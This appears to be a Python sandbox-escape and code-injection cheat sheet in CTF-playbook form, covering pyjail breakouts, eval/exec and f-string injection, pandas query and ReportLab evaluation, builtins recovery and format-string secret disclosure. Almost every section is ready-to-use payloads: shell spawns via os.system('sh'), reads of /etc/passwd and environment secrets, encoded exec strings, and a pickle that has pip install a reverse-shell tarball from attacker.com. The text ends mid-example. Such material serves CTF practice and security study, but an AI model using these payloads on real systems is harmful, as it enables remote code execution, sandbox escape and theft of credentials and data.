## Sandbox Triage

**When to use:** Immediately after gaining code execution inside a restricted Python runtime, before crafting payloads — you need to know which primitives are actually reachable.

1. Probe for direct execution primitives already in scope:

```
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")
```

2. Probe import-based primitives:

```
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *
```

3. Probe file primitives (read out of jail, or drop a loader script):

```
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')
```

4. Python 2.7 only:

```
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

5. Confirm module search order — a writable directory on `sys.path` means you can shadow a module the jail later imports:

```
python3 -c 'import sys; print(sys.path)'
```

| Condition | Note |
|---|---|
| Python 2 | `input()` evaluates its argument as Python before raising `EOFError` — use it to run code |
| Writable dir on `sys.path` | Place a malicious module to be imported later |
| `open()` available | Write a helper file, then import/exec it |

## Pickle Sandbox Bypass via Installed Packages

**When to use:** The target deserializes attacker-controlled pickle data with restricted unpicklers, but the host interpreter has many site-packages installed.

**Preconditions:** `pickle.loads`/`Unpickler.load` reaches `__reduce__`; the interpreter's site-packages are importable by the unpickler process.

1. Confirm the default package inventory of the target environment (Qubole default package list is a common baseline).
2. Build a pickle whose reduction callable imports `pip`:

```
import pickle, os, base64, pip
class P(object):
def __reduce__(self):
return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

3. Note the semantics: the pickle references `pip.main`; the victim does not need pip preinstalled for the *import* to succeed in environments where `pip` is present in the runtime image — verify pip availability on the target before relying on it.
4. Swap the reduction argument to install a package from your host:

```
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

5. To avoid leaving an installed package behind, craft the tarball so `setup.py` fails after the reverse shell is spawned, then decompress the archive, edit `setup.py` to embed your callback host/port, and repackage.

## Expression Evaluation Probe

**When to use:** Input appears to be passed to an expression evaluator and you need to confirm evaluation versus reflection before investing in RCE.

1. Inject a harmless call and adapt quotes to the surrounding injection context:

```
"+str(True)+" # If True is printed, the expression was evaluated.
```

2. Treat a positive result as evaluation only. The sink may expose a restricted expression language with no statement or OS-command capability; confirm by attempting attribute traversal before assuming RCE.

## eval / exec Payload Crafting

**When to use:** The sink is `eval`/`exec`/`compile` and direct statements are filtered or the sink forbids `;` and newlines.

**Preconditions:** `exec` accepts multi-line strings and `;`; `eval` accepts neither (walrus operator is the alternative for assignment inside `eval`).

1. Use separators that survive the filter:

```
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', ' ', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', ' ', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', ' ', 'exec'))
```

2. When characters are banned, encode the payload as octal, hex, or Base64:

```
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

3. Use the walrus operator to inject a variable while staying a single expression:

```
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
```

## F-String Re-Evaluation Sinks

**When to use:** The application builds an f-string from user data and then evaluates that f-string — the interpreter executes anything inside `{...}` on the second pass. Not SSTI; no template engine involved.

**Preconditions:** `eval`/`exec` receives a string of the form `f'''...'''` or `f"..."` containing interpolated user data. Permitted characters typically include braces, quotes, dots, underscores, parentheses.

1. Recognize the vulnerable pattern:

```
def template(first, last, gender):
text = f"Patient {first} {last} ({gender})"
return eval(f"f'''{text}'''")
```

2. Confirm evaluation semantics locally:

```
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

3. Escalate to command execution:

```
{__import__("os").popen("id").read()}
```

4. If spaces or shell metacharacters are stripped, Base64 the command and decode inside the expression:

```
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

5. Hunt for the sink across the codebase — grep for these shapes:

| Pattern | Grep hint |
|---|---|
| f-string eval | `eval(f"f'''{` |
| f-string eval, double quotes | `eval(f'f"{` |
| rebuild-then-evaluate | `compile(` / `exec(` fed by a concatenated string |
| regex-validated XML/JSON | allowlists that permit `{}` and quotes |

6. If the sink sits behind a Flask endpoint reading `request.data`, remember `curl -d` defaults to `application/x-www-form-urlencoded` and leaves `request.data` empty. Send a non-form content type:

```
curl http://127.0.0.1:54321/addPatient \
-X POST \
-H 'Content-Type: application/xml' \
-d ' a b app 1 01/01/2000 {2+3} '
```

## Pandas `query` Expression Evaluation

**When to use:** The app imports a DataFrame and calls `.query()` with attacker-influenced expressions.

**Preconditions:** pandas is importable; the expression reaches `pandas.eval` with the `@` variable reference form.

1. Try direct command execution in the query expression:

```
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")
```

2. If pandas reports "Only named functions are supported", traverse the class globals instead:

```
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

3. `read_pickle` in the expression gives you an arbitrary-deserialization channel — see the pickle section.

## ReportLab / xhtml2pdf Triple-Bracket Evaluation

**When to use:** PDF generation uses ReportLab or xhtml2pdf, and `[[...]]` expressions in markup are evaluated.

**Preconditions:** Vulnerable versions only — ReportLab / xhtml2pdf builds vulnerable to CVE-2023-33733 (`rl_safe_eval` sandbox weakness). Verify the deployed version is unpatched before relying on this.

1. Inject a triple-bracket expression into the rendered content (attribute values such as font color are evaluated and can carry the payload).
2. The expression abuses `rl_safe_eval` to reach `function.__globals__` and `os.system`, and must return a value that keeps rendering stable so the document does not abort.
3. Reference reproduction of the `rl_safe_eval` escape chain and the stable-render requirement before adapting to your input vector.

## Structural Pattern Matching as Implicit Attribute Read

**When to use:** An AST filter rejects `ast.Attribute` reads or `getattr()` but permits `match`/`case`; you need to read an attribute through the class-pattern path.

**Preconditions:** Python 3.10+ (PEP 634) — `ast.MatchClass` exists. `match`/`case` statements are allowed in the injected source. Requires a class whose `__match_args__` you can set to a mutable class. Not a bypass when the inspected object is a proxy enforcing the same restriction.

1. Build a mutable class without relying on `__build_class__` (use `namedtuple`), and synthesize dunder names at runtime if literal dunder strings are filtered:

```
from collections import namedtuple

def dunder(name):
return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
case Record(reduce_method):
function = reduce_method(4)[0]
print(function) #
```

2. Understand what this yields: protocol 4 returns `copyreg.__newobj__` as the first element of the reconstruction recipe — a real Python function you can pattern-match next.
3. Read `__globals__` from that function via a second class pattern. This requires the sandbox's replaced `type()` to return a mutable function-type proxy that still passes the function instance check:

```
FunctionProxy = type(lambda: None) # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
case FunctionProxy(module_globals):
real_builtins = module_globals[dunder("builtins")]
importer = real_builtins[dunder("import")]
```

4. With `importer` in hand, proceed to the builtins recovery payloads below. Against the real immutable function type this path fails.

## Encoding-Based Bypasses (UTF-7 and friends)

**When to use:** The sandbox or its filters operate on raw bytes and you can supply a source file / encoded string that the interpreter decodes.

**Preconditions:** Target reads source with an encoding declaration (or you control the decode call). Python 2 and 3 differ in how `# -*- coding: utf_7 -*-` is honored.

1. Verify the codec behavior:

```
assert b"+AAo-".decode("utf_7") == "\n"
```

2. Deliver the encoded source (leading whitespace stripped so the coding declaration is recognized):

```
payload = """
# -*- coding: utf_7 -*-
def f(x):
return x
#+AAo-print(open("/flag.txt").read())
""".lstrip()
```

3. Alternative codecs to try when UTF-7 is blocked: `raw_unicode_escape`, `unicode_escape`.

## RCE Without Explicit Calls

**When to use:** The jail blocks calls (no `(` usage), so you need code to execute purely as a side effect of object construction, decoration, or interpreter shutdown.

### Decorator-based execution

1. Use `input` as the carrier: the decorated class object is passed to `input`, whose return value is fed to `exec`:

```
@exec
@input
class X:
pass
```

Semantics: `X = input(X)` then `X = exec(X)` — your code is executed when the prompt appears.

2. Avoid `input` entirely using `str.format` as a decorator:

```
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### Operator-overloading execution

3. Overload dunder operators so the payload string is executed when the operation fires:

```
class RCE:
def __init__(self):
self += "print('Hello from __init__ + __iadd__')"
__iadd__ = exec #Triggered when object is created
def __del__(self):
self -= "print('Hello from __del__ + __isub__')"
__isub__ = exec #Triggered when object is created
__getitem__ = exec #Trigerred with obj[ ]
__add__ = exec #Triggered with obj +

rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

sys.modules["pwnd"] = RCE()
exit()
```

4. Extend to the remaining operators — each fires on the corresponding expression:

```
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k = 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k >= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

### Creating objects without calling the constructor

5. Metaclass route — `Sub[...]` triggers the metaclass `__getitem__`:

```
class Metaclass(type):
__getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
pass # Nothing special to do

Sub['import os; os.system("sh")']
```

6. Exception route — raising the class instantiates it without an explicit call:

```
class RCE(Exception):
def __init__(self):
self += 'import os; os.system("sh")'
__iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object
```

7. Exception route with `__add__` and a caught instance:

```
class Klecko(Exception):
__add__ = exec

try:
raise Klecko
except Klecko as k:
k + 'import os; os.system("sh")' #RCE abusing __add__
```

### Interpreter-level hooks

8. `sys.excepthook` fires on unhandled exceptions:

```
class X:
def __init__(self, a, b, c):
self += "os.system('sh')"
__iadd__ = exec
sys.excepthook = X
1/0 #Trigger it
```

9. Overwrite `__import__` so the interpreter's own module import triggers your payload:

```
class X():
def __init__(self, a, b, c, d, e):
self += "print(open('flag').read())"
__iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

## Reading Files via `help` / `license` Printer

**When to use:** `open` is unavailable but `help` and the `license` printer are, and you want to read a local file.

1. Redirect the printer's filename list and hijack the context manager protocol:

```
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
pass
```

## Recovering Builtins

**When to use:** `__builtins__` is stripped from the namespace — you still need imports, `open`, and command execution.

**Preconditions:** At least one module is already imported into the interpreter (the interpreter preloads a large set), and you can read attributes/globals.

1. Python 3 — borrow builtins from a global function's `__globals__` or from a builtin's `__self__`:

```
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

get_flag.__globals__['__builtins__']
```

2. Python 3 — harvest builtins from a loaded class's `__init__`:

```
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

3. Python 2 — subclasses offsets (index 40 file I/O, 59 import machinery):

```
reload(__builtins__)
import __builtin__

().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

4. Python 2 and 3 — the `catch_warnings` shortcut:

```
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

5. Once builtins are in hand:

```
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

## Globals and Locals Discovery

**When to use:** You need to know which names, modules, and configuration objects are reachable before building a payload.

1. Inspect namespaces:

```
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': , '__spec__': None, '__annotations__': {}, '__builtins__': , 'attr': , 'a': , 'b': , 'c': , '__warningregistry__': {...}, 'z': }
>>> locals()
{'__name__': '__main__', ... 'z': }
```

2. Pull globals from a function or from a class instance's `__init__`:

```
get_flag.__globals__
class_obj.__init__.__globals__
```

3. Enumerate classes holding globals:

```
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) ]
```

## Subclass Enumeration Without `__class__` / `__base__`

**When to use:** `__class__` and `__base__` are blocked, or the jail forbids calls so you need a non-call route.

1. Standard accessors:

```
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()
```

2. Alternative spellings that dodge literal `__base__`/`__class__` filters:

```
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()
```

3. No-call route (reach `breakpoint` via the register builtin):

```
().__class__.__class__.__subclasses__(().__class__.__class__)[0].register.__builtins__["breakpoint"]() # From https://github.com/salvatore-abello/python-ctf-cheatsheet/tree/main/pyjails#no-builtins-no-mro-single-exec
```

4. String-attribute route (Jinja/Django-style `attr` filter environments):

```
(''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()|attr('__getitem__')(132)|attr('__init__')|attr('__globals__')|attr('__getitem__')('popen'))('cat+flag.txt').read()
(''|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')(1)|attr('\x5f\x5fsubclasses\x5f\x5f')()|attr('\x5f\x5fgetitem\x5f\x5f')(132)|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('popen'))('cat+flag.txt').read()
```

## Locating Loaded Dangerous Libraries

**When to use:** You have subclass access but no direct `import`; you need to find a live module object that already holds `os`, `subprocess`, `sys`, etc.

1. List classes whose `__init__` globals reference `sys`:

```
[ x.__name__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "sys" in x.__init__.__globals__ ]
```

2. Pull the module object out of a matching class and call through it:

```
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "sys" in x.__init__.__globals__ ][0]["sys"].modules["os"].system("ls")
```

3. Library-specific variants:

```
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "os" in x.__init__.__globals__ ][0]["os"].system("ls")
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "os" == x.__init__.__globals__["__name__"] ][0]["system"]("ls")
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "'os." in str(x) ][0]['system']('ls')

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "subprocess" == x.__init__.__globals__["__name__"] ][0]["Popen"]("ls")
[ x for x in ''.__class__.__base__.__subclasses__() if "'subprocess." in str(x) ][0]['Popen']('ls')
[ x for x in ''.__class__.__base__.__subclasses__() if x.__name__ == 'Popen' ][0]('ls')

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "__bultins__" in x.__init__.__globals__ ]
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"].__import__("os").system("ls")

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "'_sitebuiltins." in str(x) and not "_Helper" in str(x) ][0]["sys"].modules["os"].system("ls")

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "commands" in x.__init__.__globals__ ][0]["commands"].getoutput("ls")

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "pty" in x.__init__.__globals__ ][0]["pty"].spawn("ls")

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "importlib" in x.__init__.__globals__ ][0]["importlib"].import_module("os").system("ls")
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "importlib" in x.__init__.__globals__ ][0]["importlib"].__import__("os").system("ls")
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "'imp." in str(x) ][0]["importlib"].import_module("os").system("ls")
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "'imp." in str(x) ][0]["importlib"].__import__("os").system("ls")

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "pdb" in x.__init__.__globals__ ][0]["pdb"].os.system("ls")
```

4. Automate the sweep across candidate modules and functions:

```
bad_libraries_names = ["os", "commands", "subprocess", "pty", "importlib", "imp", "sys", "builtins", "pip", "pdb"]
bad_func_names = ["system", "popen", "getstatusoutput", "getoutput", "call", "Popen", "spawn", "import_module", "__import__", "load_source", "execfile", "execute", "__builtins__"]
for b in bad_libraries_names + bad_func_names:
vuln_funcs = [ x.__name__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) for k in x.__init__.__globals__ if k == b ]
print(f"{b}: {', '.join(vuln_funcs)}")
```

## Recursive Gadget Finder

**When to use:** None of the manual enumerations produced a usable handle; you want an exhaustive map of reachable `globals`, `builtins`, `open`, and dangerous modules.

**Preconditions:** `dir`/`getattr` available; the script calls arbitrary callables during traversal, which can crash the interpreter — disable that behavior if it happens.

1. Run the finder locally inside the target interpreter and read the `SEARCH_FOR` dict at the end. The script walks from three roots: the empty string, all loaded subclasses, and global functions.

```
import os, sys # Import these to find more gadgets

SEARCH_FOR = {
# Misc
"__globals__": set(),
"builtins": set(),
"__builtins__": set(),
"open": set(),

# RCE libs
"os": set(),
"subprocess": set(),
"commands": set(),
"pty": set(),
"importlib": set(),
"imp": set(),
"sys": set(),
"pip": set(),
"pdb": set(),

# RCE methods
"system": set(),
"popen": set(),
"getstatusoutput": set(),
"getoutput": set(),
"call": set(),
"Popen": set(),
"spawn": set(),
"import_module": set(),
"__import__": set(),
"load_source": set(),
"execfile": set(),
"execute": set()
}

MAX_CONT = 4

def check_recursive(element, cont, name, orig_n, orig_i, execute):
if cont > MAX_CONT:
return

for k in SEARCH_FOR:
if k in dir(element) or (type(element) is dict and k in element):
SEARCH_FOR[k].add(f"{orig_i}: {orig_n}.{name}")

for new_element in dir(element):
try:
check_recursive(getattr(element, new_element), cont+1, f"{name}.{new_element}", orig_n, orig_i, execute)

# WARNING: Calling random functions sometimes kills the script
# Comment this part if you notice that behaviour!!
if execute:
try:
if callable(getattr(element, new_element)):
check_recursive(getattr(element, new_element)(), cont+1, f"{name}.{new_element}()", orig_i, execute)
except:
pass

except:
pass

# If in a dict, scan also each key, very important
if type(element) is dict:
for new_element in element:
check_recursive(element[new_element], cont+1, f"{name}[{new_element}]", orig_n, orig_i)

def main():
print("Checking from empty string...")
total = [""]
for i,element in enumerate(total):
print(f"\rStatus: {i}/{len(total)}", end="")
cont = 1
check_recursive(element, cont, "", str(element), f"Empty str {i}", True)

print()
print("Checking loaded subclasses...")
total = "".__class__.__base__.__subclasses__()
for i,element in enumerate(total):
print(f"\rStatus: {i}/{len(total)}", end="")
cont = 1
check_recursive(element, cont, "", str(element), f"Subclass {i}", True)

print()
print("Checking from global functions...")
total = [print, check_recursive]
for i,element in enumerate(total):
print(f"\rStatus: {i}/{len(total)}", end="")
cont = 1
check_recursive(element, cont, "", str(element), f"Global func {i}", False)

print()
print(SEARCH_FOR)

if __name__ == "__main__":
main()
```

2. Tuning: raise `MAX_CONT` for deeper coverage (slow), keep it at 4 for a fast first pass.

## Format String Exploitation (`str.format`)

**When to use:** Attacker-controlled data is interpolated with `str.format` / f-string formatting where the format spec is derived from user input.

**Preconditions:** The template string (not the value) must contain attacker data. Attribute access via `.` and item access via `[]` are permitted.

1. Read attributes and dict items through the format field:

```
CONFIG = {
"KEY": "ASXFYFGK78989"
}

class PeopleInfo:
def __init__(self, fname, lname):
self.fname = fname
self.lname = lname

def get_name_for_avatar(avatar_str, people_obj):
return avatar_str.format(people_obj = people_obj)

people = PeopleInfo('GEEKS', 'FORGEEKS')

st = "{people_obj.__init__.__globals__[CONFIG][KEY]}"
get_name_for_avatar(st, people_obj = people)
```

2. Enumerate an object's internals with `__dict__`:

```
get_name_for_avatar("{people_obj.__init__.__globals__[os].__dict__}", people_obj = people)
```

3. Force conversion with `!s`, `!r`, `!a`:

```
st = "{people_obj.__init__.__globals__[CONFIG][KEY]!a}"
get_name_for_avatar(st, people_obj = people)
```

4. Custom formatters via `__format__` (useful to confirm control over format specs):

```
class HAL9000(object):
def __format__(self, format):
if (format == 'open-the-pod-bay-doors'):
return "I'm afraid I can't do that."
return 'HAL 9000'

'{:open-the-pod-bay-doors}'.format(HAL9000())
#I'm afraid I can't do that.
```

### Sensitive Data Disclosure Payloads

5. Dump internals directly:

```
{whoami.__class__.__dict__}
{whoami.__globals__[os].__dict__}
{whoami.__globals__[os].environ}
{whoami.__globals__[sys].path}
{whoami.__globals__[sys].modules}

# Access an element through several links
{whoami.__globals__[server].__dict__[bridge].__dict__[db].__dict__}
```

6. Cross-object secret extraction:

```
secret_variable = "clueless"
x = new_user.User(username='{i.find.__globals__[so].mapperlib.sys.modules[__main__].secret_variable}',password='lol')
str(x) # Out: clueless
```

### Format String → Library Loading

7. Format strings cannot call functions (no parentheses), so `"{0.system("/bin/sh")}".format(os)` is out. They can, however, index with `[]` — reach a gadget whose `__getitem__`/`__getattr__` loads a library from disk:

```
class LibraryLoader(object):
def __init__(self, dlltype):
self._dlltype = dlltype

def __getattr__(self, name):
if name[0] == '_':
raise AttributeError(name)
try:
dll = self._dlltype(name)
except OSError:
raise AttributeError(name)
setattr(self, name, dll)
return dll

def __getitem__(self, name):
return getattr(self, name)

cdll = LibraryLoader(CDLL)
pydll = LibraryLoader(PyDLL)
```

8. Use the gadget to load a file you previously wrote/uploaded to the target:

```
'{i.find.__globals__[so].mapperlib.sys.modules[ctypes].cdll[/path/to/file]}'
```

## Object Introspection

**When to use:** You need to inspect a function or class you cannot call — extracting the flag, constants, or logic from bytecode.

1. Inventory the namespace and the target function:

```
dir() #General dir() to find what we have loaded
dir(get_flag)
```

2. Read the global environment:

```
get_flag.func_globals
get_flag.__globals__
CustomClassObject.__class__.__init__.__globals__
```

3. Access the code object and its attributes:

```
get_flag.__code__
compile("print(5)", "", "single")
dir(get_flag.__code__)
```

4. Extract constants, names, and variable metadata:

```
get_flag.__code__.co_consts
# (None, 1, 'secretcode', 'some', 'array', 'THIS-IS-THE-FALG!', 'Nope')

get_flag.__code__.co_names
get_flag.__code__.co_varnames
get_flag.__code__.co_cellvars
get_flag.__code__.co_freevars
get_flag.__code__.co_code
```

5. Disassemble:

```
import dis
dis.dis(get_flag)
```

6. If `dis` cannot be imported, take the raw bytecode and constants locally and disassemble them off-target — `LOAD_CONST` values are not shown inline, so correlate offsets with `co_consts`:

```
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
```

## Recompiling Leaked Code Objects

**When to use:** You can read a function's code object but cannot call it; you want to execute the leaked logic (or a locally compiled equivalent) inside the jail.

**Preconditions:** `eval`/`exec` available, or the ability to construct `code`/`function` objects. `CodeType` parameter order differs across versions — read it on the target.

1. Read the target's signature:

```
import types
types.CodeType.__doc__
'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n flags, codestring, constants, names, varnames, filename, name,\n firstlineno, linetable[, freevars[, cellvars]])\n\nCreate a code object. Not for the faint of heart.'
```

2. Build the code object type and construct one:

```
code_type = type((lambda: None).__code__)
code_obj = code_type(co_argcount, co_kwonlyargcount,
co_nlocals, co_stacksize, co_flags,
co_code, co_consts, co_names,
co_varnames, co_filename, co_name,
co_firstlineno, co_lnotab, freevars=None,
cellvars=None)

eval(code_obj) #Execute as a whole script
```

3. Recreate a leaked function and call it:

```
fc = get_flag.__code__
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

4. Compile locally, execute remotely — read `co_code`/`co_consts`/`co_names` from your own function and replay it in the jail:

```
#Locally
def read():
return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', ' ', 1, '', (), ()))

mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', ' ', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

5. If `eval`/`exec` are blocked, construct a function object — expect `constructor not accessible in restricted mode` because the sandbox replaced the type; you need a non-restricted function to instantiate it:

```
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## Decompiling Compiled Python

**When to use:** You have a `.pyc` or a compiled binary and need source-level understanding.

1. Extract the `.pyc` from a compiled binary (exe/elf) or request the `.pyc` from the target.
2. Load it into an online decompiler (decompiler.com) or use a local decompiler (`uncompyle6`, `pycdc`, `decompyle3` — pick one matching the bytecode magic of the target Python version).
3. Confirm the decompiled output against `co_consts`/`co_names` extracted from the live function — constants often confirm the real secret even if decompilation is imperfect.

## Assert Bypass via Optimized Mode

**When to use:** The target process runs with `python -O` / `PYTHONOPTIMIZE`, which strips `assert` and any `if __debug__` guarded logic.

**Preconditions:** Interpreter started with `-O` (assertions removed) — verify with `__debug__`.

1. Confirm the mode:

```
python3 -c 'print(__debug__)'
# False under -O
```

2. Recognize the bypassed pattern — the check vanishes entirely:

```
def check_permission(super_user):
try:
assert(super_user)
print("\nYou are a super user\n")
except AssertionError:
print(f"\nNot a Super User!!!\n")
